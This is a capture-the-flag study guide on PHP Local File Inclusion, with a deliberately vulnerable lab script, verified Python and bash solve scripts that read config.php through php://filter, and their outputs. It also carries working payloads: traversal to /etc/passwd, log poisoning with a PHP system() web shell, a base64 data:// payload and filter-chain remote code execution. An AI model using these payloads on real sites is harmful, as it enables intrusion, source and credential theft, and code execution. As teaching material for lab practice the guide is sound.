# Local File Inclusion (LFI)

> **Category:** Web · Server-side · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s16_lfi.py` (verified ✔, real PHP 8.3)
> **Related:** [18 Path traversal](../../challenge-types/path-traversal/README.md) · [17 RFI](../../challenge-types/remote-file-inclusion/README.md) · [19 File upload](../../challenge-types/file-upload-vulnerabilities/README.md)
> **Practice first:** exercise W16 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** The application passes user input to a **code-inclusion** function (PHP `include`/`require`, or template loaders) to load a local file. Unlike path traversal (which *reads* files), inclusion *executes* PHP files and prints the rest, which leads to source disclosure through PHP wrappers and often to RCE.
- **Objective:** Read configuration and source (passwords, flags), and escalate to code execution where possible.
- **Concepts:** `include` semantics, PHP stream wrappers (`php://filter`, `data://`, `php://input`), appended extensions, log poisoning.
- **Why organisers use it:** Classic PHP bug with a rich escalation ladder.
- **Difficulty:** Beginner (read `/etc/passwd`) to Advanced (filter-chain RCE).

## Recognition
- **Parameters:** `?page=`, `?file=`, `?lang=en`, `?template=`, `?view=`, `?module=`, `?inc=`, especially in **PHP** sites (`.php` URLs, `X-Powered-By: PHP`, `PHPSESSID` cookie).
- **Signals:** Changing `?page=about` to `?page=xyz` gives a blank page or `failed to open stream: No such file`; values look like file names without extensions (the code appends `.php`).
- **Different from [18](../../challenge-types/path-traversal/README.md):** including `config.php` returns **nothing** (the PHP executed), while a traversal download returns the PHP source. That difference identifies inclusion.

## Prerequisites
- **Essential**
  - `include($_GET['page'] . '.php')`: the appended `.php` limits you to `.php` files, unless you use wrappers. (Null bytes `%00` stopped working in PHP 5.3.4.)
  - **`php://filter/convert.base64-encode/resource=config`** encodes the file *before* include, so PHP sees base64 text, not code, and prints it. This is the standard way to read PHP source through LFI.
  - Traversal: `../../../../etc/passwd` (when no suffix is appended).
- **Helpful**
  - Other wrappers: `data://text/plain;base64,<b64 php>` (needs `allow_url_include`), `php://input` (code in POST body; needs `allow_url_include`), `expect://id` (rare extension), `zip://` and `phar://` (include from an uploaded archive).
  - Interesting files: `/etc/passwd`, `/proc/self/environ`, `/proc/self/cmdline`, app `config.php`, `.env`, `/var/log/apache2/access.log`, `/var/log/nginx/access.log`.
- **Advanced:** Log poisoning (put PHP in your User-Agent, then include the access log); `PHP_SESSION_UPLOAD_PROGRESS` session-file inclusion; **php://filter chains** that build arbitrary PHP from conversion filters (RCE with no upload; `php_filter_chain_generator`).

## Tools
| Tool | Use | Command |
|---|---|---|
| curl | Wrapper payloads (encode properly) | `curl -s 'http://t/index.php?page=php://filter/convert.base64-encode/resource=config' \| base64 -d` |
| ffuf + LFI wordlist | Find readable files / depth | `ffuf -u 'http://t/?page=FUZZ' -w seclists/Fuzzing/LFI/LFI-Jhaddix.txt -fs <size>` |
| `php_filter_chain_generator.py` | RCE via filter chains | `python3 php_filter_chain_generator.py --chain '<?php system($_GET[0]);?>'` |
| `encoding_detector.py` | Decode the base64 output | — |

### Scripts and automation
- **Source dumper loop** (reads every PHP file you discover):
  ```bash
  for f in index config home db functions admin; do
    echo "== $f.php"; curl -s "http://t/index.php?page=php://filter/convert.base64-encode/resource=$f" | base64 -d 2>/dev/null; done
  ```
- **Log poisoning (manual):**
  ```bash
  curl -s -A '<?php system($_GET["c"]); ?>' http://t/                       # write to access.log
  curl -s 'http://t/index.php?page=/var/log/apache2/access&c=id'           # include it (suffix: .log? adjust)
  ```

## Solving workflow
1. **Identify the include parameter** and the normal behaviour. Note whether values have an extension (`about` vs `about.php`).
2. **Test inclusion vs reading:** request a known PHP page by name (`?page=index` or `?page=config`). Blank or executed output means inclusion.
3. **Read source with php://filter:** `?page=php://filter/convert.base64-encode/resource=<name>` and base64-decode the result. Start with the vulnerable file itself (`index`), then whatever it references (`config`, `db`, `functions`).
4. **Traversal for non-PHP files:** if no suffix is appended, use `../` sequences to `/etc/passwd`. If a suffix is appended, `php://filter/.../resource=/etc/passwd` still won't help (`.php` is appended), so look for PHP files instead.
5. **Escalate to RCE** in order of convenience: `data://` / `php://input` (if `allow_url_include`) → include an uploaded file ([19](../../challenge-types/file-upload-vulnerabilities/README.md)) → log poisoning → session files → php://filter chain.
6. **Use RCE** to `ls` and `cat` the flag.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"A tiny multi-page site. The database password is in config.php, which is never shown to visitors."* Target: `http://localhost:5007/index.php?page=home`.

**Vulnerable code** (`php/index.php`):
<!-- BEGIN lab-source php/index.php -->
_Vulnerable code: `challenges/web/scripts/lab/php/index.php`_

```php
<?php
// 16 LOCAL FILE INCLUSION: ?page=home  -> include("home.php")
// The developer appends ".php" and thinks that makes it safe.
$page = $_GET['page'] ?? 'home';
include($page . '.php');
```
<!-- END lab-source php/index.php -->

**Solve script:**
<!-- BEGIN demo-code s16 -->
_File: `challenges/web/scripts/lab/solves/s16_lfi.py`_

```python
"""16 Local File Inclusion (PHP): include($page . '.php') -> read PHP source with php://filter."""
import base64
import requests
from common import PHP, step, show, find_flag, done


def get(page):
    r = requests.get(f"{PHP}/index.php", params={"page": page})
    return r.status_code, r.text


step("Normal use")
show("page=about", get("about"))
step("Traversal: try a file that does not end in .php (the suffix gets appended)")
show("page=../../../../etc/passwd", get("../../../../etc/passwd")[1][:200])
step("Including config directly EXECUTES it: PHP runs, output is empty")
show("page=config", get("config"))
step("php://filter base64-encodes the file before include, so we see the source")
code, body = get("php://filter/convert.base64-encode/resource=config")
show("raw", body)
src = base64.b64decode(body.strip()).decode()
show("decoded config.php", src)
done(find_flag(src))
```
<!-- END demo-code s16 -->

**Actual output:**
<!-- BEGIN demo-output s16 -->
```text
$ python3 solves/s16_lfi.py
[*] Normal use
    page=about: (200, '<p>About this site.</p>\n')
[*] Traversal: try a file that does not end in .php (the suffix gets appended)
    page=../../../../etc/passwd: 
[*] Including config directly EXECUTES it: PHP runs, output is empty
    page=config: (200, '')
[*] php://filter base64-encodes the file before include, so we see the source
    raw: PD9waHAKJGRiX3Bhc3MgPSAnRkxBR3twaHBfZmlsdGVyX3JlYWRzX3NvdXJjZX0nOwo=
    decoded config.php: <?php
$db_pass = 'FLAG{php_filter_reads_source}';
[+] FLAG: FLAG{php_filter_reads_source}
```
<!-- END demo-output s16 -->

**Interpretation:** `page=about` works normally. `../../../../etc/passwd` returns nothing, because the code looks for `/etc/passwd.php`, which doesn't exist (and PHP warnings are hidden). `page=config` returns an **empty** 200: `config.php` was executed (it only assigns a variable), which proves *inclusion*. The `php://filter` wrapper turned the source into base64 before inclusion, so it was printed instead of run. Decoding reveals `$db_pass` = the flag.

**Why it works:** `include` accepts stream wrappers, not just file paths. Appending `.php` doesn't stop wrappers: `resource=config` + `.php` = `resource=config.php`.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s16 -->
_File: `challenges/web/scripts/lab/solves/s16_lfi.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 16 LFI from a Kali terminal: including config prints nothing (it runs); php://filter base64 returns the source.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5007/index.php
echo "[*] page=config -> $(curl -s -G $U --data-urlencode 'page=config' | wc -c) bytes"
curl -s -G $U --data-urlencode 'page=php://filter/convert.base64-encode/resource=config' | base64 -d | tee /tmp/wk/w16
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w16 | head -1)"
```
<!-- END demo-kali s16 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s16 -->
```text
$ bash solves/s16_lfi.sh
[*] page=config -> 0 bytes
<?php
$db_pass = 'FLAG{php_filter_reads_source}';
[+] FLAG: FLAG{php_filter_reads_source}
```
<!-- END demo-kali-output s16 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Expecting `/etc/passwd` to work when `.php` is appended:** it won't on modern PHP.
- **Not base64-decoding whitespace-wrapped output:** strip HTML around the base64 first.
- **Wrong relative path in `resource=`:** it's relative to the including script's directory. Use absolute paths if unsure (`/var/www/html/config`).
- **Wrapper disabled** (`allow_url_include=Off` blocks `data://`/`php://input`, though `php://filter` still works). Don't give up on reading source.
- **Dead end:** wrappers rejected (an allowlist like `in_array($page, [...])`). Then it's not LFI; check other parameters.

### Advanced techniques and variations
- **php://filter chain RCE** (no upload needed, PHP ≥ 7): generate a chain that produces `<?php system($_GET[0]);?>` from nothing, then append `&0=id`.
- **`phar://` deserialization** via any file function ([23](../../challenge-types/insecure-deserialization/README.md)).
- **`/proc/self/fd/N`** to include files the process has open (uploads in progress).
- **Non-PHP LFI:** Node `res.render(userInput)` (template file choice), Python `open()` (that's [18](../../challenge-types/path-traversal/README.md)), Java JSP includes.

## Quick reference
| | |
|---|---|
| **Recognise** | PHP + `?page=`/`?file=`/`?lang=`; config page includes to blank |
| **First 3 actions** | `?page=config` (blank → inclusion) · `php://filter/convert.base64-encode/resource=index` · decode and follow includes |
| **Tools** | curl + base64, ffuf LFI lists, filter-chain generator |
| **Key payloads** | `php://filter/convert.base64-encode/resource=config` · `../../../../etc/passwd` (no suffix) · `data://text/plain;base64,PD9waHAgc3lzdGVtKCdpZCcpOz8+` |
| **Next steps** | RCE via upload/log/filter chain → read flag |
| **Pitfalls** | appended suffix, relative resource paths, assuming wrappers off |
